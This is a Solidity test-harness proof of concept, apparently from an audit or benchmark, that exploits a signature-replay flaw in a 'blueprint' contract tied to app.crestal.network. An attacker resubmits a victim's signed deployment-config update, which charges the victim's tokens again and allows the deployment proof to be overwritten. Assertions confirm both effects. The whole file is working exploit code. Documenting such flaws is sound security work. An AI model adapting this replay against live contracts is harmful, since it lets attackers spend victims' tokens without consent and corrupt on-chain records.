// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L11b1_r2 is ExhibitHarness {
    uint256 constant CREATE_COST = 100e18;
    uint256 constant UPDATE_COST = 10e18;
    string constant SERVER_URL = "app.crestal.network";
    string constant PROPOSAL = "base64Proposal";
    string constant CONFIG1 = "config-v1";
    string constant PROOF1 = "proof-v1";
    string constant PROOF2 = "proof-v2";

    function exploit() internal override {
        uint256 alicePk = 0xA11CE;
        address alice = vm.addr(alicePk);
        address bob = address(0xB0B);

        _configure();
        mockToken.mint(alice, 1000e18);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        bytes32 requestID = _createAgent(alice);
        bytes memory sig = _signUpdate(alicePk, CONFIG1);

        _updateWithSig(alice, requestID, CONFIG1, sig);
        _submitProof(requestID, PROOF1);

        uint256 beforeReplay = mockToken.balanceOf(alice);
        _updateWithSig(bob, requestID, CONFIG1, sig);
        uint256 afterReplay = mockToken.balanceOf(alice);
        assertEq(beforeReplay - afterReplay, UPDATE_COST, "replay did not charge victim");

        _submitProof(requestID, PROOF2);
        assertEq(
            keccak256(bytes(blueprint.getDeploymentProof(requestID))),
            keccak256(bytes(PROOF2)),
            "proof not overwritten after replay reset"
        );
    }

    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), CREATE_COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);
    }

    function _createAgent(address alice) private returns (bytes32 requestID) {
        vm.startPrank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
        requestID = blueprint.createAgentWithToken(
            projectId, PROPOSAL, workerAddress, SERVER_URL, address(mockToken)
        );
        vm.stopPrank();
    }

    function _signUpdate(uint256 pk, string memory config) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, config, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _updateWithSig(address caller, bytes32 requestID, string memory config, bytes memory sig) private {
        vm.prank(caller);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, config, sig
        );
    }

    function _submitProof(bytes32 requestID, string memory proof) private {
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, proof);
    }
}
